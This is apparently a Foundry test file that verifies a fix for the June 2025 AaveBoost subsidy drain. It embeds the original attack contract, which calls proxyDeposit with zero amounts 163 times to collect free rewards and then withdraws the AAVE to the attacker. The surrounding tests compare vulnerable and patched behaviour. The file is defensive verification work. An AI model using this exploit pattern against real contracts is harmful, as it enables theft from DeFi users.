// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the AaveBoost (June 2025) subsidy drain.
//
// The fix (patch/fix.diff): proxyDeposit() always pulls the caller's `amount` first and
// adds the booster-funded REWARD only for a non-zero deposit to a recipient that has not
// been boosted before (new `boosted` mapping, appended after REWARD). The patched runtime
// in patch/runtime/<address>.hex is patch/src/contracts/AaveBoost.sol compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-06-AAVEBoost_exp -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IAaveBoostLike {
    function proxyDeposit(address asset, address recipient, uint128 amount) external;
    function REWARD() external view returns (uint128);
    function boosted(address) external view returns (bool);
}

interface IAavePoolLike {
    function withdraw(address asset, address recipient, uint128 amount, bool claim) external;
}

address constant AAVE_POOL = 0xf36F3976f288b2B4903aca8c177efC019b81D88B;
address constant AAVE = 0x7Fc66500c84A76Ad7e9c93437bFc5Ac33E2DDaE9; // AAVE token (proxy)
address constant AAVE_BOOST = 0xd2933c86216dC0c938FfAFEca3C8a2D6e633e2cA;
address constant ATTACKER = 0x5D4430D14aE1d11526ddAc1c1eF01DA3b1DaE455;
address constant WRAPPER_AAVE = 0x740836C95C6f3F49CccC65A27331D1f225138c39; // pool receipt token

/// The DeFiHackLabs attack from test/AAVEBoost_exp.sol (AttackerC), unchanged except for
/// the interface names, so it can run against both versions.
contract AaveBoostAttacker {
    function attack() public {
        require(msg.sender == ATTACKER && tx.origin == ATTACKER, "auth");

        uint256 balBoostToken = IERC20Like(AAVE).balanceOf(AAVE_BOOST);

        uint256 limit = balBoostToken / (3 * 10 ** 17);
        uint256 idx = 0;
        while (idx < 163) {
            if (idx < limit) {
                (bool ok,) = AAVE_BOOST.call(
                    abi.encodeWithSelector(IAaveBoostLike.proxyDeposit.selector, AAVE, address(this), uint128(0))
                );
                ok;
            }
            unchecked {
                idx++;
            }
        }

        if (163 >= limit) {
            uint256 aBal = IERC20Like(WRAPPER_AAVE).balanceOf(address(this));
            (bool ok1,) = AAVE_POOL.call(
                abi.encodeWithSelector(IAavePoolLike.withdraw.selector, AAVE, address(this), uint128(aBal), false)
            );
            ok1;
            uint256 uBal = IERC20Like(AAVE).balanceOf(address(this));
            IERC20Like(AAVE).transfer(ATTACKER, uBal);
        }
    }
}

contract AAVEBoostPatchTest is Test {
    uint256 constant SEED = 48.9 ether; // the PoC deal()s this much AAVE and receipt token to the exploit
    // The offline fork state already has code at this test's first CREATE address (the original
    // testPoC() hits CreateCollision there), so the exploit is deployed with CREATE2 instead.
    bytes32 constant SALT = keccak256("AAVEBoost_patch");
    string constant PATCHED_RUNTIME = "patch/runtime/0xd2933c86216dc0c938ffafeca3c8a2d6e633e2ca.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 22685443);
        vm.label(AAVE_BOOST, "AaveBoost");
        vm.label(AAVE_POOL, "AavePool");
        vm.label(AAVE, "AAVE");
        vm.label(WRAPPER_AAVE, "wrapperAaveToken");
    }

    function _applyPatch() internal {
        vm.etch(AAVE_BOOST, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Same setup and call as testPoC(): deploy from the attacker, deal the seed, attack.
    function _attack() internal returns (AaveBoostAttacker attC) {
        attC = new AaveBoostAttacker{salt: SALT}();
        vm.startPrank(ATTACKER, ATTACKER);
        deal(AAVE, address(attC), SEED);
        deal(WRAPPER_AAVE, address(attC), SEED);
        attC.attack();
        vm.stopPrank();
    }

    /// The attack as the real attack contract ran it (attack tx 0xc4ef3b5e...): no deal()t seed, the
    /// exploit starts empty. The EVM Playground replays this run in both Vulnerable and Patched mode.
    function _attackUnseeded() internal returns (AaveBoostAttacker attC) {
        attC = new AaveBoostAttacker{salt: SALT}();
        vm.startPrank(ATTACKER, ATTACKER);
        attC.attack();
        vm.stopPrank();
    }

    /// Control without the seed: on the original code the free receipts redeem for the booster's AAVE.
    function test_vulnerable_unseededAttackProfits() public {
        uint256 boostBefore = IERC20Like(AAVE).balanceOf(AAVE_BOOST);
        uint256 attackerBefore = IERC20Like(AAVE).balanceOf(ATTACKER);
        _attackUnseeded();
        uint256 gain = IERC20Like(AAVE).balanceOf(ATTACKER) - attackerBefore;
        emit log_named_decimal_uint("vulnerable, unseeded: AaveBoost AAVE after", IERC20Like(AAVE).balanceOf(AAVE_BOOST), 18);
        emit log_named_decimal_uint("vulnerable, unseeded: attacker AAVE gain", gain, 18);
        assertEq(boostBefore - IERC20Like(AAVE).balanceOf(AAVE_BOOST), 163 * 0.3 ether, "163 x REWARD left the booster");
        assertEq(gain, 163 * 0.3 ether, "the attacker redeemed the free receipts for the booster's AAVE");
    }

    /// Patched, without the seed (the run the Playground replays): the attacker gets nothing.
    function test_patched_unseededAttackGetsNothing() public {
        _applyPatch();
        uint256 boostBefore = IERC20Like(AAVE).balanceOf(AAVE_BOOST);
        uint256 attackerBefore = IERC20Like(AAVE).balanceOf(ATTACKER);
        AaveBoostAttacker attC = _attackUnseeded();
        emit log_named_decimal_uint("patched, unseeded: AaveBoost AAVE after", IERC20Like(AAVE).balanceOf(AAVE_BOOST), 18);
        emit log_named_decimal_uint("patched, unseeded: attacker AAVE gain", IERC20Like(AAVE).balanceOf(ATTACKER) - attackerBefore, 18);
        assertEq(IERC20Like(AAVE).balanceOf(AAVE_BOOST), boostBefore, "booster reserve untouched");
        assertEq(IERC20Like(AAVE).balanceOf(ATTACKER), attackerBefore, "attacker gains nothing");
        assertEq(IERC20Like(WRAPPER_AAVE).balanceOf(address(attC)), 0, "no free receipt tokens");
    }

    /// Control: on the original code the booster's AAVE reserve becomes the exploit's receipt tokens.
    function test_vulnerable_reserveDrained() public {
        uint256 boostBefore = IERC20Like(AAVE).balanceOf(AAVE_BOOST);
        uint256 poolBefore = IERC20Like(AAVE).balanceOf(AAVE_POOL);
        AaveBoostAttacker attC = _attack();
        uint256 boostAfter = IERC20Like(AAVE).balanceOf(AAVE_BOOST);
        uint256 receipts = IERC20Like(WRAPPER_AAVE).balanceOf(address(attC));
        emit log_named_decimal_uint("vulnerable: AaveBoost AAVE before", boostBefore, 18);
        emit log_named_decimal_uint("vulnerable: AaveBoost AAVE after", boostAfter, 18);
        emit log_named_decimal_uint("vulnerable: exploit receipt tokens", receipts, 18);
        emit log_named_decimal_uint("vulnerable: attacker AAVE", IERC20Like(AAVE).balanceOf(ATTACKER), 18);
        assertEq(boostBefore - boostAfter, 163 * 0.3 ether, "163 x REWARD left the booster");
        assertEq(receipts, SEED + 163 * 0.3 ether, "the exploit was credited 163 free REWARDs");
        assertEq(IERC20Like(AAVE).balanceOf(AAVE_POOL), poolBefore + 163 * 0.3 ether, "pool holds the booster's AAVE");
    }

    /// The patched contract: every zero-amount call reverts; the reserve stays and no receipts are minted.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 boostBefore = IERC20Like(AAVE).balanceOf(AAVE_BOOST);
        uint256 poolBefore = IERC20Like(AAVE).balanceOf(AAVE_POOL);
        AaveBoostAttacker attC = _attack();
        uint256 receipts = IERC20Like(WRAPPER_AAVE).balanceOf(address(attC));
        emit log_named_decimal_uint("patched: AaveBoost AAVE before", boostBefore, 18);
        emit log_named_decimal_uint("patched: AaveBoost AAVE after", IERC20Like(AAVE).balanceOf(AAVE_BOOST), 18);
        emit log_named_decimal_uint("patched: exploit receipt tokens", receipts, 18);
        emit log_named_decimal_uint("patched: attacker AAVE", IERC20Like(AAVE).balanceOf(ATTACKER), 18);
        assertEq(IERC20Like(AAVE).balanceOf(AAVE_BOOST), boostBefore, "booster reserve untouched");
        assertEq(IERC20Like(AAVE).balanceOf(AAVE_POOL), poolBefore, "no booster AAVE deposited");
        assertEq(receipts, SEED, "no free receipt tokens");
        assertLe(IERC20Like(AAVE).balanceOf(ATTACKER), SEED, "attacker gets back at most the dealt seed");
        assertFalse(IAaveBoostLike(AAVE_BOOST).boosted(address(attC)), "no bonus recorded");
    }

    /// The patch keeps the booster working: a real deposit gets REWARD once, a second one is a plain deposit
    /// paid by the depositor, and the receipts redeem for AAVE.
    function test_patched_realDepositBoostedOnce() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint128 reward = IAaveBoostLike(AAVE_BOOST).REWARD();
        assertEq(reward, 0.3 ether);
        deal(AAVE, alice, 20 ether);
        uint256 boostBefore = IERC20Like(AAVE).balanceOf(AAVE_BOOST);

        vm.startPrank(alice);
        IERC20Like(AAVE).approve(AAVE_BOOST, type(uint256).max);
        IAaveBoostLike(AAVE_BOOST).proxyDeposit(AAVE, alice, 10 ether);
        assertEq(IERC20Like(WRAPPER_AAVE).balanceOf(alice), 10 ether + reward, "first deposit boosted");
        assertEq(IERC20Like(AAVE).balanceOf(AAVE_BOOST), boostBefore - reward, "booster paid REWARD once");
        assertEq(IERC20Like(AAVE).balanceOf(alice), 10 ether, "alice paid her 10 AAVE");
        assertTrue(IAaveBoostLike(AAVE_BOOST).boosted(alice));

        IAaveBoostLike(AAVE_BOOST).proxyDeposit(AAVE, alice, 5 ether);
        assertEq(IERC20Like(WRAPPER_AAVE).balanceOf(alice), 15 ether + reward, "second deposit not boosted");
        assertEq(IERC20Like(AAVE).balanceOf(AAVE_BOOST), boostBefore - reward, "booster paid nothing more");
        assertEq(IERC20Like(AAVE).balanceOf(alice), 5 ether, "alice paid her 5 AAVE");

        IAavePoolLike(AAVE_POOL).withdraw(AAVE, alice, uint128(15 ether + reward), false);
        vm.stopPrank();
        assertEq(IERC20Like(AAVE).balanceOf(alice), 20 ether + reward, "receipts redeem 1:1 for AAVE");
        assertEq(IERC20Like(WRAPPER_AAVE).balanceOf(alice), 0);
    }

    /// The fallback branch no longer deposits the booster's own AAVE for an amount it never received.
    function test_patched_fallbackPullsDepositorFunds() public {
        _applyPatch();
        // Empty the reserve below REWARD (as after the real attack) so the fallback branch runs.
        uint256 reserve = IERC20Like(AAVE).balanceOf(AAVE_BOOST);
        vm.prank(AAVE_BOOST);
        IERC20Like(AAVE).transfer(address(0xdead), reserve - 0.0486 ether);
        address bob = makeAddr("bob");
        deal(AAVE, bob, 1 ether);

        vm.startPrank(bob);
        IERC20Like(AAVE).approve(AAVE_BOOST, type(uint256).max);
        IAaveBoostLike(AAVE_BOOST).proxyDeposit(AAVE, bob, 0.04 ether);
        vm.stopPrank();
        assertEq(IERC20Like(AAVE).balanceOf(AAVE_BOOST), 0.0486 ether, "booster balance unchanged");
        assertEq(IERC20Like(AAVE).balanceOf(bob), 0.96 ether, "bob paid for his own deposit");
        assertEq(IERC20Like(WRAPPER_AAVE).balanceOf(bob), 0.04 ether);
    }
}
